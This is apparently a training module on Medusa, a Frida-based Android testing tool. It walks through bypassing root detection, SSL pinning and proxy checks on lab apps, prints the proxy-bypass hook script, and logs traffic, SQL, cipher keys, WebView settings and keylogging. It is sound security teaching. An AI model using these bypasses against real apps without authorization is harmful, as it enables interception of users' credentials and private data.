| `Session Saving` | Persist session data and scripts across testing sessions for long-term workflows or reproducibility. |

In the following paragraphs, we'll learn how to:

- Bypass protections like SSL pinning and root detection  
- Analyze app communication with local databases  
- Review encryption mechanisms and assess WebView security  
- Detect spyware, SMS fraud, click fraud, and backdoors  
- Enumerate and hook methods to understand and manipulate app behavior 

#### Mango

`Mango`, often referred to as Medusa's twin brother, is a companion tool designed to streamline the mobile app assessment workflow. It enhances visibility into app components and automates common setup and analysis tasks.

| **Capabilities** | **Description** |
|------------------|-----------------|
| `Android Manifest Parsing` | Parses the manifest to extract permissions, component declarations, and app configuration. |
| `Attack Surface Enumeration` | Identifies exported activities, services, broadcast receivers, and deep links. |
| `Application Tracking` | Maintains a log of previously analyzed apps for quick reference and correlation. |
| `Automation of Routine Tasks` | Simplifies setup steps such as MITM proxying, APK patching, ADB wrapping, and proxy configuration. |


---

## Setting Up Medusa

This example will primarily use an Android Virtual Device (AVD), although the process is compatible with any physical or emulated Android device. Let’s begin by connecting to the device via ADB and installing the application.

```shell
adb connect

connected to 192.168.1.5:5001
```

Medusa is available for download on [GitHub](https://github.com/Ch0pin/medusa?tab=readme-ov-file). After we've cloned the repository, we can install the required libraries and run `medusa.py`.

```shell
git clone https://github.com/Ch0pin/medusa.git
cd medusa
pip3 install -r requirements.txt
python3 medusa.py

[2024-09-07 07:55:06,744 - INFO] -  Loading modules...
[2024-09-07 07:55:06,753 - INFO] -  Total modules available 119
[2024-09-07 07:55:06,753 - INFO] -  All one....

    ███╗   ███╗███████╗██████╗ ██╗   ██╗███████╗ █████╗ 
    ████╗ ████║██╔════╝██╔══██╗██║   ██║██╔════╝██╔══██╗    
    ██╔████╔██║█████╗  ██║  ██║██║   ██║███████╗███████║
    ██║╚██╔╝██║██╔══╝  ██║  ██║██║   ██║╚════██║██╔══██║
    ██║ ╚═╝ ██║███████╗██████╔╝╚██████╔╝███████║██║  ██║
    ╚═╝     ╚═╝╚══════╝╚═════╝  ╚═════╝ ╚══════╝╚═╝  ╚═╝ (Android) Version: dev  
                                    
 🪼 Type help for options 🪼 



[2024-09-07 07:55:06,754 - INFO] -  Available devices:

0) Device(id="local", name="Local System", type='local')
1) Device(id="socket", name="Local Socket", type='remote')
2) Device(id="barebone", name="GDB Remote Stub", type='remote')
3) Device(id="emulator-5554", name="Android Emulator 5554", type='usb')

Enter the index of the device to use:
```

Upon launch, Medusa automatically detects connected devices. In this example, the Android Emulator is detected and listed as device `3`.

Before continuing, confirm that `frida-server` is running on the Android device. You can check this by executing the following:

```shell
adb shell frida-server --version

16.3.3
```

If you're using an Android Virtual Device (AVD), download the correct `frida-server` binary from the official [Frida GitHub releases](https://github.com/frida/frida/releases). Be sure to select the version that matches the CPU architecture of the virtual device.

Once downloaded, rename the binary, push it to a writable directory on the device, set executable permissions, and start the server.

```shell
wget https://github.com/frida/frida/releases/download/16.4.10/frida-server-16.4.10-android-arm64.xz
adb root
unxz frida-server-16.4.10-android-arm64.xz
mv frida-server-16.4.10-android-arm64 frida-server
adb push frida-server /data/local/tmp/
adb shell chmod +x /data/local/tmp/frida-server
adb shell /data/local/tmp/frida-server &

[1] 99344
```

---

## Exploring Medusa

Medusa provides a wide range of utilities to streamline mobile app testing. After launch, it prompts us to select the target device. In this case, we enter `3` to connect to the emulator.

```shell
Enter the index of the device to use: 3

Device properties:

[ro.product.manufacturer]: [Google]
[ro.product.name]: [sdk_gphone64_arm64]
[ro.product.name_for_attestation]: []
[ro.build.version.all_codenames]: [REL]
[ro.build.version.base_os]: []
[ro.build.version.codename]: [REL]
[ro.build.version.incremental]: [eng.corell.20240611.200207]
[ro.build.version.known_codenames]: [Base,Base11,Cupcake,Donut,Eclair,Eclair01,EclairMr1,Froyo,Gingerbread,GingerbreadMr1,Honeycomb,HoneycombMr1,HoneycombMr2,IceCreamSandwich,IceCreamSandwichMr1,JellyBean,JellyBeanMr1,JellyBeanMr2,Kitkat,KitkatWatch,Lollipop,LollipopMr1,M,N,NMr1,O,OMr1,P,Q,R,S,Sv2,Tiramisu,UpsideDownCake]
[ro.build.version.min_supported_target_sdk]: [28]
[ro.build.version.preview_sdk]: [0]
[ro.build.version.preview_sdk_fingerprint]: [REL]
[ro.build.version.release]: [14]
[ro.build.version.release_or_codename]: [14]
[ro.build.version.release_or_preview_display]: [14]
[ro.build.version.sdk]: [34]
[ro.build.version.security_patch]: [2023-10-05]
[ro.build.id]: [UP1A.231005.007.A1]
[ro.build.tags]: [test-keys]

- 3rd party installed applications:

[0] com.hackthebox.myapp
(emulator-5554) medusa➤
```

Once connected, Medusa displays system and build properties for the selected device, along with a list of installed third-party applications. Notable fields include:

- `ro.product.manufacturer` / `ro.product.name`: Identifies the device vendor and model.
- `ro.build.version.release` / `ro.build.version.sdk`: Indicates the Android OS version.
- `ro.build.version.security_patch`: Highlights the patch level, useful for identifying vulnerable builds.
- `ro.build.tags`: If set to `test-keys`, it typically indicates a rooted or non-production image.

To view the full list of available commands, type `help -v` or `man`.

```shell
(emulator-5554) medusa➤man

<SNIP>
                Usefull utilities:

                        - c [command]               : Run a shell command
                        - cc [command]              : Run a shell command on the mobile device
                        - clear                     : Clear the screen
                        - shell                     : Open an interactive shell
                ----------------------------------------------------------------------------------------------------
                        - dump [package_name]       : Dump the requested package name (works for most unpackers)
                        - list [-a, -s, -3]         : List all, system or 3rd party packages
                        - list 'package_name' path  : List data/app paths of 3rd party packages
                        - loaddevice                : Load or reload a device
                        - reload [-r recipe]        : Reload the modules. Use -r to load a recipe (see export command)
                        - status                    : Print Current Package/Libs/Native-Functions
                        - strace package_name       : logs system calls, signal deliveries, and changes of process state 
                        - type 'text'               : Send a text to the device

                ==============================================================================================

<SNIP>
```

#### Medusa Modules

Medusa comes with a collection of pre-built, customizable Frida scripts, referred to as `modules`. These are designed to hook into specific API calls at runtime and are categorized by functionality such as root detection bypass, SSL pinning circumvention, spyware detection, encryption analysis, and more.

To list all available modules, you can use the `search` command. To narrow results, simply pass a keyword.

```shell
(emulator-5554) medusa➤search bypass

root_detection/rootbeer_detection_bypass
root_detection/rootbeer_detection_bypass_no_obfuscation
root_detection/universal_root_detection_bypass
flutter/verify_cert_chain_bypass_v7a
flutter/verify_cert_chain_bypass_v8a
flutter/verify_cert_chain_bypass_x86_64
http_communications/facebook_ssl_pinning_bypass
http_communications/universal_SSL_pinning_bypass
http_communications/tiktok_ssl_pinning_bypass
http_communications/ssl-pinning-bypass
http_communications/instagram_ssl_pinning_bypass
http_communications/snapchat_ssl_pinning_bypass
```

This output includes a range of modules targeting SSL pinning, certificate validation, and root detection.

Before using a module, it's useful to enumerate installed apps on the target device. The `list` command shows all apps, while `list -3` restricts output to third-party apps.

```shell
(emulator-5554) medusa➤list -3

- 3rd party installed applications:

[0] com.hackthebox.myapp
```

Using the package name, we can also retrieve various app paths such as code location, resource path, and native library directories.

```shell
(emulator-5554) medusa➤list com.hackthebox.myapp path

--------------------com.hackthebox.myapp paths--------------------
    codePath=/data/app/~~R5sjVcpIN6F9e0iwKaQMIQ==/com.hackthebox.myapp-MB5hwQFX7HfTvUDMwVF-9g==
    resourcePath=/data/app/~~R5sjVcpIN6F9e0iwKaQMIQ==/com.hackthebox.myapp-MB5hwQFX7HfTvUDMwVF-9g==
    legacyNativeLibraryDir=/data/app/~~R5sjVcpIN6F9e0iwKaQMIQ==/com.hackthebox.myapp-MB5hwQFX7HfTvUDMwVF-9g==/lib
    primaryCpuAbi=arm64-v8a
```

---

## Bypassing Security Mechanisms

With the basics covered, let's explore some of Medusa's most practical modules for assessing common mobile app defenses.

#### Root Detection Bypass

For demonstration purposes, we'll simulate a rooted device using an AVD. This setup is only required if you're running the following example in an emulator.

```shell
adb root
adb shell "echo 'test' > /data/local/su"
```

The example banking app includes a root detection mechanism that prevents it from running on rooted devices.

![MyBank app screen displaying message 'Rooted device detected!'.](images/module-281-053.png)

We can bypass this restriction using one of Medusa's built-in root detection bypass modules. First, search for modules related to root detection.

```shell
(emulator-5554) medusa➤search root

root_detection/rootbeer_detection_bypass
root_detection/rootbeer_detection_bypass_no_obfuscation
root_detection/universal_root_detection_bypass
```

For this example, we'll use the `rootbeer_detection_bypass_no_obfuscation` module.

```shell
(emulator-5554) medusa➤use root_detection/rootbeer_detection_bypass_no_obfuscation 

Current Mods:
0) root_detection/rootbeer_detection_bypass_no_obfuscation
```

Once selected, `compile` the module before execution.

```shell
(emulator-5554) medusa➤compile

Script is compiled
```

To view all currently selected modules, we can run `show mods`.

```shell
(emulator-5554) medusa➤show mods

Current Mods:
0) root_detection/rootbeer_detection_bypass_no_obfuscation
```

Removing a module is also possible.

```shell
(emulator-5554) medusa➤rem root_detection/rootbeer_detection_bypass_no_obfuscation 

Removed module(s) starting with : root_detection/rootbeer_detection_bypass_no_obfuscation
```

Tab-completion is supported in most Medusa commands. After removing a module and selecting a new one, always remember to re-run `compile`.

Now restart the app by attaching the script with the following command:

```shell
(emulator-5554) medusa➤run -f com.hackthebox.myapp

Spawned package : com.hackthebox.myapp on pid 6104
(in-session) type ? for options:➤
---------LOADING ANTI ROOT DETECTION SCRIPT-------------------
Hooking method: isAnyPackageFromListInstalled
Hooking method: canLoadNativeLibrary
Hooking method: checkForBinary
Hooking method: checkForBusyBoxBinary
Hooking method: checkForDangerousProps
Hooking method: checkForMagiskBinary
Hooking method: checkForNativeLibraryReadAccess
Hooking method: checkForRWPaths
Hooking method: checkForRootNative
Hooking method: checkForSuBinary
Hooking method: checkSuExists
Hooking method: detectPotentiallyDangerousApps
Hooking method: detectPotentiallyDangerousApps
Hooking method: detectRootCloakingApps
Hooking method: detectRootCloakingApps
Hooking method: detectRootManagementApps
Hooking method: detectRootManagementApps
Hooking method: detectTestKeys
Hooking method: isRooted
Hooking method: isRootedWithBusyBoxCheck
Hooking method: isRootedWithoutBusyBoxCheck
Hooked method: isRooted
```

This output shows Medusa successfully hooking common root detection methods and overriding their results. Back on the device, the app now launches normally.

![MyBank app screen with login prompt using biometrics, 'Login' button, message 'Root detection bypassed', and link to terms and conditions.](images/module-281-054.png)

While in a Medusa session, an interactive prompt allows you to issue in-session commands. If no prompt appears, press `Return` to bring it up. Use `?` to list available commands:

```shell
(in-session) type ? for options:➤?

Available commands: 
    'c'     clear the screen 
    'e'     exit the session
    'r'     reload the script in case it changed
    'rs'    reset the scratchpad
    'sus'   suspend the output 
    'i'     print information about the application
    't'     trace a method and print the stack trace (e.g. t com.foo.bar.func)
    '?'     print this help message
```

To exit the in-session shell, type `e`. If you're switching to a different module, remove the previous one with `rem`, or use `reset`.

```shell
(emulator-5554) medusa➤reset

Script has been reset
```

#### SSL Pinning Bypass

Before beginning, confirm that Burp Suite is properly configured and that your device is routing traffic through Burp's proxy. Then, enable interception and open the target app.

In this example, the login screen stores user credentials, but the password field is not visible.

![Login screen for Pinned app with fields for username and password, 'Login' button, and message 'You are logged in.](images/module-281-056.png)

Attempting to intercept the login request results in the following error.

![Event log showing an error at 17:46:12 on 8 Sep 2024. Source: Proxy. Message: "The client failed to negotiate a TLS connection to pinned.com:443; Received fatal alert: certificate_unknown."](images/module-281-055.png)

Burp's event log indicates that the app failed to negotiate a TLS connection, most likely due to SSL pinning.

Using the `search` command, let's find any relevant Medusa modules.

```shell
(emulator-5554) medusa➤search ssl

http_communications/facebook_ssl_pinning_bypass
http_communications/universal_SSL_pinning_bypass
http_communications/tiktok_ssl_pinning_bypass
http_communications/openssl_boringssl_key_capture
http_communications/libssl_ssl_set_custom_verify
http_communications/ssl-pinning-bypass
http_communications/instagram_ssl_pinning_bypass
http_communications/snapchat_ssl_pinning_bypass
```

This outputs the module `http_communications/universal_SSL_pinning_bypass` among others. Let's use this module to compile the script and start the app, this time using Medusa.

```shell
(emulator-5554) medusa➤use http_communications/universal_SSL_pinning_bypass
(emulator-5554) medusa➤compile
(emulator-5554) medusa➤run -f com.example.pinned

Spawned package : com.example.pinned on pid 9801
(in-session) type ? for options:➤
-------------Universal ssl pinning bypass V2------------------

===
* Injecting hooks into common certificate pinning methods *
===
* Setup custom trust manager
* Unable to hook into okhttp3 pinner
* Unable to hook into trustkit pinner
* Setup TrustManagerImpl pinning
* Unable to hook into Appcelerator pinning

-------------------Application Info--------------------

- Frida version: 16.1.11
- Script runtime: QJS
- Application Name: android.app.Application
- Files Directory: /data/user/0/com.example.pinned/files
- Cache Directory: /data/user/0/com.example.pinned/cache
- External Cache Directory: /storage/emulated/0/Android/data/com.example.pinned/cache
- Code Cache Directory: /data/user/0/com.example.pinned/code_cache
- Obb Directory: /storage/emulated/0/Android/obb/com.example.pinned
- Package Code Path: /data/app/~~yskI4ZVybp18YfLcfp9qKw==/com.example.pinned-GNNJJPUM23K7gQTLzulXsw==/base.apk

-------------------EOF Application Info-----------------

! Intercepted trustmanager request
```

Once the app is started, tap the `LOGIN` button. The message `! Intercepted trustmanager request` should appear in Medusa's output. 

Checking Burp, we will see that it has successfully intercepted the request, revealing the user's password `Password123!`.

![Proxy intercept showing two HTTP requests. First at 17:52:44 to pinned.com via POST. Request details include username and password. Second at 17:53:21 to connectivitycheck.gstatic.com via GET.](images/module-281-057.png)

#### Proxy Check Bypass

Android apps commonly implement proxy checks to detect whether traffic is being routed through a proxy server, since it is often a sign of interception or a man-in-the-middle attack. A typical implementation in Java looks like this:

```java
import android.net.Proxy;
import android.util.Log;

public class ProxyCheck {
    
    public static void checkForProxy() {
        String proxyAddress = System.getProperty("http.proxyHost");
        String proxyPort = System.getProperty("http.proxyPort");

        // Log the proxy settings
        if (proxyAddress != null && !proxyAddress.isEmpty() && proxyPort != null) {
            Log.d("ProxyCheck", "Proxy is set: " + proxyAddress + ":" + proxyPort);
          	finish();
        } else {
            Log.d("ProxyCheck", "No proxy is set.");
        }
    }
}
```

This check can cause an app to immediately close if proxy settings are detected. For example, our target music app displays a `Proxy detected and blocked` Toast before terminating.

To bypass this, we use Medusa's module search.

```shell
(emulator-5554) medusa➤search proxy

http_communications/system_get_proxy
```

Let's use this module and try to start the app once again using Medusa.

```shell
(emulator-5554) medusa➤use http_communications/system_get_proxy
(emulator-5554) medusa➤compile
(emulator-5554) medusa➤run -f com.hackthebox.myapp

Spawned package : com.hackthebox.myapp on pid 5783
(in-session) type ? for options:➤[+] Detected call to getProperty: system.certs.enabled
[+] Detected call to getProperty: http.proxyHost
[+] Detected call to getProperty: http.proxyPort
[+] Detected call to getProperty: java.vm.name
[+] Detected call to getProperty: java.vm.version

-------------------Application Info--------------------

- Frida version: 16.1.11
- Script runtime: QJS
- Application Name: android.app.Application
- Files Directory: /data/user/0/com.hackthebox.myapp/files
- Cache Directory: /data/user/0/com.hackthebox.myapp/cache
- External Cache Directory: /storage/emulated/0/Android/data/com.hackthebox.myapp/cache
- Code Cache Directory: /data/user/0/com.hackthebox.myapp/code_cache
- Obb Directory: /storage/emulated/0/Android/obb/com.hackthebox.myapp
- Package Code Path: /data/app/~~4lG2Yode35zIXzDXxJzmTg==/com.hackthebox.myapp-_wLdE4P4Yy6CQL76MSqxAA==/base.apk

-------------------EOF Application Info-----------------
```

The `getProperty` calls are intercepted, and the app successfully launches.

![App screen titled "Musick" with options: Discover Music, Subscribe, Promotion Code. Text: "Discover Tracks, Create Memories." Link: Configure IP Address.](images/module-281-058.png)

Using the `c` command, we can execute shell commands outside of Medusa to read the content of the script we just used.

```shell
(emulator-5554) medusa➤c cat modules/http_communications/system_http_proxy_get.med
{
    "Name": "http_communications/system_get_proxy",
    "Description": "Returns return \"null:null\"; for System.getProperty proxy host and port",
    "Help": "Bypass the check performed by some apps to trace existance of a proxy",
    "Code": " 

{
    var systemProp = Java.use('java.lang.System');
    var overloadCount7 = systemProp['getProperty'].overloads.length;

    for (var i = 0; i < overloadCount7; i++) 
    {

        systemProp['getProperty'].overloads[i].implementation = function() 
        {
            var retval = this['getProperty'].apply(this, arguments);
            if(arguments[0]=='http.proxyPort' || arguments[0]=='http.proxyHost')
            {
                colorLog(\"[+] Detected call to \" +'getProperty: '+ arguments[0],{ c: Color.Green });
                retval = \"null\";
            }
            else 
            {
                colorLog(\"[+] Detected call to \" +'getProperty: '+ arguments[0],{ c: Color.Green });
                return retval;
            }

        }
    }
}
```

As we can see in the snippet above, the `retval` value is set to `null` after the arguments of the `getProperty` method are hooked. This adjustment ensures that the check (`if (proxyAddress != null && !proxyAddress.isEmpty()`) is successfully bypassed.

---
## Logging Components

#### URI Logging

To monitor URIs used by an application, we can use Medusa's `uri_logger` module. It hooks into Java's `URI`, `URL`, OkHttp, and Android;s `Uri` objects.

```shell
(emulator-5554) medusa➤search uri

risky_api_calls/risky_grant_uri_perm
helpers/android_net_uri
http_communications/uri_logger
```

Let's use the following module to try and retrieve any URIs used by the app.

```shell
(1emulator-5554) medusa➤use http_communications/uri_logger

Current Mods:
0) http_communications/uri_logger
```

Next, we compile it and run it.

```shell
(emulator-5554) medusa➤compile
(emulator-5554) medusa➤run -f com.hackthebox.myapp 

Spawned package : com.hackthebox.myapp on pid 15719
(in-session) type ? for options:➤
-----------------------https://github.com/CreditTone/hooker/blob/master/js/url.js-------------------------
--------------------------------------------------------------------------
{"invokeId":"87636391","executor":"Class","threadId":"2","threadName":"main","text":"[+] URL:content://com.hackthebox.myapp.infoprovider","startTime":1725876200029}
--------------------------------------------------------------------------
[+] URL:https://86.487.3.874/receive

-------------------Application Info--------------------

- Frida version: 16.1.11
- Script runtime: QJS
- Application Name: com.hackthebox.myapp.Update
- Files Directory: /data/user/0/com.hackthebox.myapp/files
- Cache Directory: /data/user/0/com.hackthebox.myapp/cache
- External Cache Directory: /storage/emulated/0/Android/data/com.hackthebox.myapp/cache
- Code Cache Directory: /data/user/0/com.hackthebox.myapp/code_cache
- Obb Directory: /storage/emulated/0/Android/obb/com.hackthebox.myapp
- Package Code Path: /data/app/~~6zX60s20uKtbuURyNOfH_w==/com.hackthebox.myapp-iFCu09-w5JRzG7AbV4SeHw==/base.apk

-------------------EOF Application Info-----------------

[+] URL:https://86.487.3.874/receive
--------------------------------------------------------------------------
[+] URL:http://clickads.profitgenerator.xyz/
--------------------------------------------------------------------------
[+] URL:https://156.87.643.87/api/logkey
--------------------------------------------------------------------------
[+] URL:https://86.487.3.874/
--------------------------------------------------------------------------
```


After granting necessary permissions and interacting with the app's interface, Medusa logs both local and external URIs. The internal content URI suggests access to a custom ContentProvider (`content://com.hackthebox.myapp.infoprovider`). Network endpoints reveal potential ad tracking  (`http://clickads.profitgenerator.xyz/`) and API calls `(https://156.87.643.87/api/logkey`) used for exfiltration or telemetry.

#### Database Queries

Medusa's `db_queries/SQLiteDatabase` module tracks SQL operations by hooking into the `SQLiteDatabase` class. It logs commands like queries, inserts, updates, and the associated table names and values.

```shell
(emulator-5554) medusa➤search db

db_queries/db
db_queries/SQLiteDatabase
```

Let's use the `SQLiteDatabase` script and attach it to the app.

```shell
(emulator-5554) medusa➤use db_queries/SQLiteDatabase
(emulator-5554) medusa➤compile
(emulator-5554) medusa➤run -f com.hackthebox.myapp

Spawned package : com.hackthebox.myapp on pid 20851
(in-session) type ? for options:➤-------DB SQL operations monitor by  Nishant Das Patnaik--------------
SQLiteDatabase.openDatabase path: /data/user/0/com.hackthebox.myapp/databases/dbMyNoteBook
SQLiteDatabase.openDatabase flags: undefined
SQLiteDatabase.compileStatement SQL: PRAGMA user_version;
SQLiteDatabase.insert table: Notes
SQLiteDatabase.insert nullColumnHack: null
SQLiteDatabase.insert values: name=John
SQLiteDatabase.insertWithOnConflict table: Notes
SQLiteDatabase.insertWithOnConflict nullColumnHack: null
SQLiteDatabase.insertWithOnConflict values: name=John
SQLiteDatabase.insertWithOnConflict conflictAlgorithm: 0
SQLiteDatabase.insert table: Secrets
SQLiteDatabase.insert nullColumnHack: null
SQLiteDatabase.insert values: note_secret=A1Zr9gU2yT3xL4qH5nV6bW7cM8dF9eP0
SQLiteDatabase.insertWithOnConflict table: Secrets
SQLiteDatabase.insertWithOnConflict nullColumnHack: null
SQLiteDatabase.insertWithOnConflict values: note_secret=A1Zr9gU2yT3xL4qH5nV6bW7cM8dF9eP0
SQLiteDatabase.insertWithOnConflict conflictAlgorithm: 0

-------------------Application Info--------------------

- Frida version: 16.1.11
- Script runtime: QJS
- Application Name: com.hackthebox.myapp.Update
- Files Directory: /data/user/0/com.hackthebox.myapp/files
- Cache Directory: /data/user/0/com.hackthebox.myapp/cache
- External Cache Directory: /storage/emulated/0/Android/data/com.hackthebox.myapp/cache
- Code Cache Directory: /data/user/0/com.hackthebox.myapp/code_cache
- Obb Directory: /storage/emulated/0/Android/obb/com.hackthebox.myapp
- Package Code Path: /data/app/~~wnoZqHofMXiF_USqP-cRVQ==/com.hackthebox.myapp-YYj4EWV-D0WoXK91DFt7lw==/base.apk

-------------------EOF Application Info-----------------
```

Once the app starts, the script logs the opening of a database at `/data/user/0/com.hackthebox.myapp/databases/dbMyNoteBook` and the insertion of data into the `Notes` and `Secrets` tables. Each SQL operation, including basic insertions, is detailed with specifics such as table names and the values entered.

#### Encryption

To inspect cryptographic operations, Medusa offers multiple cipher hook modules. We'll use `encryption/cipher_2`, which hooks into the `javax.crypto.Cipher` class to extract algorithms, keys, IVs, and plaintext.

```shell
(emulator-5554) medusa➤search encryption

encryption/cipher_1
encryption/cipher_2
encryption/cipher_3
encryption/hash_operations
```

In this example we will use the `encryption/cipher_2` module. Ensure you compile the module before running it.

```shell
(emulator-5554) medusa➤use encryption/cipher_2
(emulator-5554) medusa➤compile
(emulator-5554) medusa➤run -f com.hackthebox.chatapp

Spawned package : com.hackthebox.chatapp on pid 24481
(in-session) type ? for options:➤---------------Monitoring of ENCRYPTION/DECRYPTION process BY @ch0pin-----------

-------------------Application Info--------------------

- Frida version: 16.1.11
- Script runtime: QJS
- Application Name: android.app.Application
- Files Directory: /data/user/0/com.hackthebox.chatapp/files
- Cache Directory: /data/user/0/com.hackthebox.chatapp/cache
- External Cache Directory: /storage/emulated/0/Android/data/com.hackthebox.chatapp/cache
- Code Cache Directory: /data/user/0/com.hackthebox.chatapp/code_cache
- Obb Directory: /storage/emulated/0/Android/obb/com.hackthebox.chatapp
- Package Code Path: /data/app/~~bX9lZn1ssS9tissrC81Gww==/com.hackthebox.chatapp-O3DXRDm3RPwub-i4sje1rQ==/base.apk

-------------------EOF Application Info-----------------
```

Once the app is started, we type a random message and tap `SEND`. This chat application is using an end-to-end encrypted communication.

![ChatApp screen with "End-to-End Encryption." Options: Configure IP Address. Text input with placeholder "Secrete message" and a "Send" button.](images/module-281-059.png)

Looking back to Medusa's output reveals the following.

```shell
<SNIP>
[+] Algorithm: AES/CBC/PKCS5Padding Operation: Encrypting
	[-] Key (hex): [57,120,71,53,35,118,81,50,64,76,109,80,56,33,122,66]
		[-] Key (Ascii): 9xG5#vQ2@LmP8!zB
	[-] IV (hex): [52,102,82,55,33,106,87,51,64,49,110,86,54,35,121,90]
[ -------------------- ByteArray IN (Ascii) ------------------- :
Secrete message
```

The above output shows the HEX values of the Algorithm, the Key and IV used, and the decrypted text `Secret message`.

#### WebViews

The following module targets Android applications utilizing the `WebView` component, logging all related activities. It intercepts various WebView methods to enable debugging and logs details such as URL loads, JavaScript interface additions, and visibility changes. You can search for WebView-related modules with command shown below.

```shell
(emulator-5554) medusa➤search webview

webviews/hook_webviews
```

Let's select the `webviews/hook_webviews`, compile it and attach it to the application.

```shell
(emulator-5554) medusa➤use webviews/hook_webviews
(emulator-5554) medusa➤compile
(emulator-5554) medusa➤run -f com.hackthebox.myapp

Spawned package : com.hackthebox.myapp on pid 27883
(in-session) type ? for options:➤
--------WebView hook module by @Ch0pin--------------

Tracing $init [7overload(s)]
<SNIP>
```

Once the app is started, tap the `TECH TRENDS` button to read its content.

![NewsAggregator app screen with options: Tech Trends, Health Matters, Global Politics, Entertainment Buzz, Sports Update. Link: Configure IP Address.](images/module-281-060.png)

As the app loads the Webview's content, Medusa's output reveals the following information.

```shell
<SNIP>
[i] Entering Webview.$init
[i] setWebContentsDebuggingEnabled(true) -> setting webview debuggable to true.

[i] exiting Webview.$init
[i] exiting Webview.$init
[i] exiting Webview.$init
[i] exiting Webview.$init
[i] Javascript interface detected:com.hackthebox.myapp.WebViewActivity$NewsReaderInterface instatiated as: NewsReaderInterface
[i] ---------------- Dumping webview settings -------------------:
=====> Class Name: android.webkit.WebView
=====> WebView Client: com.hackthebox.myapp.WebViewActivity$1@26c96d8
     Allows Content Access: true
     Allows Javascript execution: true
     Allows File Access: false
     Allows File Access From File URLs: false
     Allows Universal Access from File URLs: false
[i] ---------------- Dumping webview settings EOF ---------------].
[i] Loading URL:http://205.78.133.92:8000/userAuth?hostIP=205.78.133.92&port=8000
```

This output confirms that debugging is enabled for the WebView instance (`setWebContentsDebuggingEnabled(true)`), and that a JavaScript interface named `NewsReaderInterface` has been instantiated. If not properly secured, this interface could be exploited via malicious JavaScript injection. 

The WebView settings allow both content and JavaScript execution (`Allows Javascript execution: true`), which significantly increases the risk of XSS attacks. While access to file URLs is disabled, the loaded URL includes explicit host IP and port parameters, which may reveal sensitive information or be susceptible to manipulation.

#### Accessing Clipboard

The Android clipboard often holds sensitive data such as passwords, financial information, or personal messages. If a malicious app can read clipboard contents, it may result in data theft, privacy violations, or financial fraud. Furthermore, if clipboard content can be modified, users may unknowingly paste altered or malicious data.

The following module hooks into the `setPrimaryClip` method of Android's `ClipboardManager` to monitor clipboard activity. It logs all clipboard content types, including text, URIs, intents, and HTML. We can locate the module with the command below:

```shell
(emulator-5554) medusa➤search clipboard

clipboard/clipboard
```

Select the `clipboard/clipboard` module, compile it, and attach it to the application that we want to examine. 

```shell
(emulator-5554) medusa➤run -n 0

Spawned package : com.hackthebox.myapp on pid 2656
(in-session) type ? for options:➤

--------Clipboard monitor by Nishant Das Patnaik----------

-------------------Application Info--------------------

- Frida version: 16.1.11
- Script runtime: QJS
- Application Name: com.hackthebox.myapp.Update
- Files Directory: /data/user/0/com.hackthebox.myapp/files
- Cache Directory: /data/user/0/com.hackthebox.myapp/cache
- External Cache Directory: /storage/emulated/0/Android/data/com.hackthebox.myapp/cache
- Code Cache Directory: /data/user/0/com.hackthebox.myapp/code_cache
- Obb Directory: /storage/emulated/0/Android/obb/com.hackthebox.myapp
- Package Code Path: /data/app/~~mHIq9NRl_jiiezrHfV0c_Q==/com.hackthebox.myapp-t8N55xJ51Z8wurWztSOLiA==/base.apk

-------------------EOF Application Info-----------------
```

Once our NoteBook application is started, let's navigate to the `NOTES` and copy a note.

![MyNoteBook app screen with meeting details for 15th March, 2 PM. Agenda: discuss timeline, review feedback, assign tasks. Bring: project report, feedback notes, laptop. Options to share and close.](images/module-281-061.png)

Medusa will output the following results.

```shell
<SNIP>
getText: Meeting with Project Team - 15th March, 2 PM
Agenda:
- Discuss timeline for the new project phase
- Review feedback from the client
- Assign tasks for next week
Bring:
- Project report
- Client feedback notes
- Laptop and charger
```

After successfully hooking the `getText` method, the contents of the note is displayed in the terminal.


# Medusa - Detecting Malicious Activities
---

## Detecting Malicious Activities

#### Spyware

This module detects keylogging behavior in Android applications by hooking into the Accessibility Service. It monitors method calls within the `AccessibilityEvent` and `AccessibilityNodeInfo` classes, logging details about event types, triggered actions, and retrieved text. Each time these methods are invoked, the script captures and displays the nature of the event, any associated UI interactions, and text content, making it easier to identify the misuse of accessibility features for keylogging. 

To look for signs of this type of malicious activity, we can use the `spyware/keylogger` module.

```shell
(emulator-5554) medusa➤use spyware/keylogger
(emulator-5554) medusa➤compile
(emulator-5554) medusa➤run -f com.hackthebox.myapp

Spawned package : com.hackthebox.myapp on pid 9543
(in-session) type ? for options:➤------------Keylogger detection module by @Ch0pin--------------

-------------------Application Info--------------------

- Frida version: 16.1.11
- Script runtime: QJS
- Application Name: com.hackthebox.myapp.Update
- Files Directory: /data/user/0/com.hackthebox.myapp/files
- Cache Directory: /data/user/0/com.hackthebox.myapp/cache
- External Cache Directory: /storage/emulated/0/Android/data/com.hackthebox.myapp/cache
- Code Cache Directory: /data/user/0/com.hackthebox.myapp/code_cache
- Obb Directory: /storage/emulated/0/Android/obb/com.hackthebox.myapp
- Package Code Path: /data/app/~~rBE1_yJlSpUrPyqiPn9ZDQ==/com.hackthebox.myapp-7u4f6GvJAgkTa3F7LY3_iQ==/base.apk

-------------------EOF Application Info-----------------
```

When the app launches, enable the Accessibility Service. Then, tap the `NOTES` button and enter the PIN `12345` to access the notes.

![MyNoteBook app screen with PIN entry field. Options: Cancel, OK. Text: "Capture Your Thoughts, Anytime, Anywhere!" Numeric keypad displayed.](images/module-281-062.png)

We notice that as the PIN is typed, each number is logged in Medusa's output, confirming that the app is abusing the Accessibility Service to log the user's input. Specifically, by calling the `getText` method.

```shell
<SNIP>
AaccessibilityNodeInfo getText called: 1
[+] AccessibilityEvent, getEventType called: 16
[+] accessibilityEvent, GetText called: [object Object]
[+] AccessibilityEvent, getEventType called: 8192
[+] AccessibilityEvent, getEventType called: 8192

<SNIP>
AaccessibilityNodeInfo getText called: •2
[+] AccessibilityEvent, getEventType called: 16
[+] accessibilityEvent, GetText called: [object Object]
[+] AccessibilityEvent, getEventType called: 8192
[+] AccessibilityEvent, getEventType called: 8192

<SNIP>
AaccessibilityNodeInfo getText called: ••3
[+] AccessibilityEvent, getEventType called: 16
[+] accessibilityEvent, GetText called: [object Object]
[+] AccessibilityEvent, getEventType called: 8192
[+] AccessibilityEvent, getEventType called: 8192

<SNIP>
AaccessibilityNodeInfo getText called: •••4
[+] AccessibilityEvent, getEventType called: 16
[+] accessibilityEvent, GetText called: [object Object]
[+] AccessibilityEvent, getEventType called: 8192
[+] AccessibilityEvent, getEventType called: 8192

<SNIP>
AaccessibilityNodeInfo getText called: ••••5
[+] AccessibilityEvent, getEventType called: 16
[+] accessibilityEvent, GetText called: [object Object]
